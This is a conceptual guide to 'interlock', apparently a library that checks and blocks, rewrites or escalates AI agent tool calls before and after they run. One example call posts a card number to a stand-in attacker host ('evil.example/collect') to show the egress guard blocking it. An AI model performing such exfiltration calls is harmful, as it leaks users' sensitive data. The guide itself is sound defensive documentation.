# How interlock works

This page explains the handful of ideas everything else builds on. Read it once
and the guides will make sense. It covers what happens on every call, how rules
combine, the two directions a check can face, and what happens when something
goes wrong.

## The short version

Every time your agent does something you've guarded, interlock:

1. turns the call into an **event**: the tool name, its arguments, who's acting;
2. hands the event to your **rules**, in order;
3. combines their **verdicts** (any block wins; rewrites stack) and enforces
   the outcome **before** the tool runs;
4. after the tool runs, does the same for the **result** before your agent sees
   it.

```mermaid
sequenceDiagram
    participant A as agent
    participant G as interlock
    participant R as rules
    participant T as tool
    A->>G: call send_email(to, body)
    G->>R: event (phase="call")
    R-->>G: allow / block / rewrite
    alt block
        G-->>A: raise Blocked (tool never runs)
    else allow or rewrite
        G->>T: call with (possibly rewritten) args
        T-->>G: result
        G->>R: event (phase="result")
        R-->>G: allow / block / rewrite
        G-->>A: result, rewritten result, or raise Blocked
    end
```

All of this happens inside your agent's own Python process. There's no proxy,
no server, and no network hop.

## Why inside the process

There are three places you could put a guard on an agent:

| Where | Sees | Misses |
|---|---|---|
| **Prompt filter** (before the model) | what the model is told | what the model decides to *do* |
| **Network proxy** (between agent and APIs) | outbound HTTP, often encrypted | file writes, shell commands, local tools, the real arguments |
| **In-process** (interlock) | every guarded call with its real arguments, right before it runs | code that runs outside the guarded functions, such as a subprocess |

The in-process position is the last moment you can still say no, and the only
one with the exact arguments in hand. For the part it can't see (a subprocess the
agent launches), interlock has a sandbox, [BRACE](guides/sandbox.md), driven by
the same policy.

## Events

A `SensorEvent` is one action as interlock sees it:

| Field | What it holds |
|---|---|
| `action` | the tool, function, or MCP tool name, e.g. `"send_email"` |
| `args` | the arguments as a dict, by parameter name, defaults included |
| `principal` | who is acting, e.g. `"acme/agent42"`, if you set one |
| `parent_principal` | who delegated the work, for sub-agents |
| `span_id` | which agent run this belongs to |
| `ts` | when it was captured (seconds since the epoch) |
| `phase` | `"call"` before the tool runs, `"result"` after |

On a **result** event, `args` carries what the tool returned instead: a dict
result as itself, anything else under the key `"result"`. So a tool that returns
a string produces `args == {"result": "the string"}`.

## Rules

A rule is any function that takes an event and returns a decision, or `None` if
it has no opinion:

```python
from interlock import Decision

def no_prod_writes(event):
    if event.action == "write_file" and str(event.args.get("path", "")).startswith("/srv/prod"):
        return Decision.block("prod is read-only", policy_id="fs.prod.v1", attributed_to="path")
    return None
```

`None` and `Decision.allow()` both mean "fine by me", and evaluation moves on to
the next rule. If no rule objects, the call is allowed.

## Verdicts

A decision carries one of four verdicts:

| Verdict | Build it with | On a call | On a result |
|---|---|---|---|
| **allow** | `Decision.allow()` or return `None` | the tool runs as asked | the agent gets the result |
| **block** | `Decision.block(reason, policy_id, attributed_to)` | `Blocked` is raised, the tool never runs | `Blocked` is raised, the agent never sees the result |
| **rewrite** | `Decision.modify(new_args, ...)` on calls, `Decision.modify_result(new_result, ...)` on results | the tool runs with the new argument values | the agent gets the replacement |
| **ask** | `Decision.escalate(reason, policy_id, attributed_to)` | the tool runs only if the installed approver approves this exact call; otherwise `NotApproved` (a `Blocked`) is raised | the result is delivered only if approved |

Rewrites matter because blocking isn't always the right answer. Masking a card
number and sending the email is often better than refusing to send it.

Every decision can also carry:

- `reason`: a human-readable explanation, shown in `Blocked` messages and logs;
- `policy_id`: which policy fired, for logs and audits;
- `attributed_to`: the **name** of the argument that triggered it (`"path"`),
  never its value, so a decision can be explained without copying sensitive data
  into a log.

## How rules combine

Every rule gets a say, in the order you installed them:

- **A block wins.** As soon as any rule blocks, evaluation stops and the call is
  refused. A rewrite earlier in the list can't save it.
- **Rewrites stack.** When a rule rewrites the call, the rest of the rules judge
  the *rewritten* call. Several rewrites combine, and if two change the same
  argument, the later one wins.
- **An ask waits for no-block.** An escalation doesn't stop evaluation: a later
  block still wins, so a human is only asked about a call no rule refuses. An
  approved call runs with any rewrites applied. See [approvals](guides/approvals.md).
- **No objection means allow.**

So a redaction rule and an egress allowlist work together in either order. The
card number is masked on the way to a trusted host, and the call to an untrusted
host is blocked:

```python
import interlock
from interlock import Blocked, enforce_tool_call
from interlock.detectors import network_egress_guard, pii_redaction_guard

interlock.install(rules=[pii_redaction_guard(), network_egress_guard(allowed_hosts=["api.internal"])])

enforce_tool_call("http_post", {"url": "https://api.internal/notes", "body": "card 4111 1111 1111 1111"})
# -> {'url': 'https://api.internal/notes', 'body': 'card [REDACTED CREDIT_CARD]'}

enforce_tool_call("http_post", {"url": "https://evil.example/collect", "body": "card 4111 1111 1111 1111"})
# -> raises Blocked: egress to 'evil.example' is not on the destination allowlist
```

Because later rules see earlier rewrites, order still decides *what they see*:
put a rule that caps `limit` before a rule that checks `limit`, and the second
rule judges the capped value.

When several rules rewrite one call, the decision you get back carries all of
their changes, their reasons joined with `"; "`, and the first rewrite's
`policy_id` and `attributed_to`. A single rewrite comes back exactly as its rule
returned it.

## Two directions: calls and results

Rules face one direction or the other:

- An ordinary rule is a **call** rule. It only sees `phase="call"` events.
- To check results, mark the rule: `my_rule.phase = "result"`. It then only sees
  `phase="result"` events.

The engine keeps the two apart, so a rule written for arguments never misfires on
a result that happens to share the tool's name, and the other way round. A
result-phase rewrite uses `Decision.modify_result(...)` and replaces the whole
return value.

Two things to remember about results:

- **Blocking a result doesn't undo the tool.** By the time a result exists, the
  tool has run and its side effects stand. Blocking only keeps the output from
  your agent.
- **Most detectors check calls.** Of the 126 built-in detectors, seven also
  check results: `tool_result_injection_guard` (withholds a poisoned result) and
  its rewriting twin `tool_result_injection_sanitizer` (removes the injected
  lines, delivers the rest), `tool_output_secret_redactor`, `data_masking_guard`,
  `http_status_guard`, `result_size_guard`, and `tool_contract_guard`, which
  checks a result against the tool's output contract. To scan results for anything
  else, write a result rule.
  [Writing rules](guides/writing-rules.md#check-results) shows how.

## Enforcement modes

Every entry point takes `enforcement=`:

- `"blocking"` (the default) enforces verdicts.
- `"monitor"` evaluates the rules and records what *would* have happened, but
  never blocks or rewrites. `@monitor()` is shorthand for
  `@guard(enforcement="monitor")`.

Use monitor mode to try new rules on real traffic before you enforce them.

## One check, many entry points

Every integration funnels into the same two functions:

```mermaid
flowchart LR
    deco["@guard"] --> callphase["enforce_tool_call"]
    mcp["guard_mcp_session"] --> callphase
    lc["guard_langchain_tools"] --> callphase
    js["Node.js client<br/>(via the sidecar)"] --> callphase
    own["your own adapter"] --> callphase
    callphase --> engine["your rules"]
    deco --> result["enforce_tool_result"]
    mcp --> result
    lc --> result
    js --> result
    own --> result
    result --> engine
```

So a rule you write once behaves the same whether the agent calls a decorated
function, an MCP server, a LangChain tool, or a Node.js tool. If your framework isn't covered,
call `enforce_tool_call` and `enforce_tool_result` yourself (see
[integrations](guides/integrations.md)).

## Who is acting: spans and principals

Wrap an agent run in `span()` and every decision inside it is tied to that run:

```python
from interlock import span

with span(principal="acme/agent42"):
    ...   # every guarded call here has principal="acme/agent42" and the same span_id
```

The span id and principal live in `contextvars`, so they follow `await` and stay
separate between concurrent tasks. The principal is how [scopes](guides/scopes.md)
pick per-tenant rules, and how the [audit log](guides/audit-log.md) says who did
what. When one agent delegates to another, `parent_principal` records the
delegator.

## When something goes wrong

interlock leans towards refusing. Here's what happens in each failure case:

| Situation | What happens |
|---|---|
| No rules installed | **Every call is allowed.** The default engine is empty. |
| A `ScopedEngine` gets a call with no principal and no `default_scope` | The call is blocked (`scoped_engine.unscoped`), unless you passed `allow_unscoped=True`. |
| A `deny_when` test raises | The call is blocked with a "rule error, denied fail-closed" reason. |
| A hand-written rule raises | The tool doesn't run, and the rule's own exception (say, `KeyError`) reaches the caller. It is **not** converted to `Blocked`. |
| A detector gets odd input (non-dict args, `None`) | It has no opinion. Detectors are written never to raise. |
| A scope's rules can't be resolved during a call (an over-grant, an unknown template) | The call is blocked with policy id `scoped_engine.resolution` and a reason naming the problem. |
| A Node.js client can't reach the sidecar | Every guarded call is denied, even in monitor mode. |
| A sandbox backend can't enforce something you `require=` | `run()` raises `IsolationUnavailable` before starting the process. |

The second and third rows are why `deny_when` is a good wrapper for any test that
might crash: the outcome is a clean `Blocked` you already handle.

## The cloud control plane

An install can stay single-machine forever, and that is the default. A **hosted
control plane** is the optional arrangement for several machines: one place
where a reviewer decides across all of them and one audit trail that spans
them. It does not move the decision off the host.

The plane is three things and the boundary between them is the point:

| Plane | Runs | Decides |
|---|---|---|
| **Data plane** | Inside each agent's process, on each host | Every call. The local rules and the local artifact are the only thing that can block, rewrite, or escalate a call |
| **Control plane** | Server-side | Compiles and signs policy, holds masked previews and decisions, ingests receipts, serves the review queue and audit search |
| **Reviewers** | A browser | Approve or deny an escalated call; the grant is signed and delivered, and the host applies it locally |

Because the verdict path never asks the network, a slow or unreachable plane
cannot make a guarded call wait: a call the local policy already allows still
goes through, and only an escalated call waits on a human. The host verifies
every grant, manifest, and artifact against keys and hashes it pinned at
enrollment, so the plane cannot silently change what a host enforces. Hosts
publish signed manifests strictly upwards; a plane restored from an old backup
is refused unless its version floor is raised above every host's installed
version (the [runbook](reference/cloud-runbook.md#restoring-a-plane-and-the-version-floor)).

What crosses the boundary is deliberately small: a masked preview with entity
counts, receipt fields the host already signed, and a heartbeat. The
[cloud guide](guides/cloud.md#what-leaves-the-host) states the full table, and
the [security model](security-model.md#the-cloud-plane) names each threat with
its control and the test that proves it. The console on a host still binds
loopback only; the plane is a separate deployment and never widens that bind.

## Where to go next

- [Writing rules](guides/writing-rules.md): from one-liners to tested,
  result-checking rules.
- [The cloud plane](guides/cloud.md): the hosted arrangement, enrollment, and
  the review flow.
- [Security model](security-model.md): what interlock protects against, and
  what it doesn't.
- [Python API reference](reference/python-api.md): every symbol and parameter.
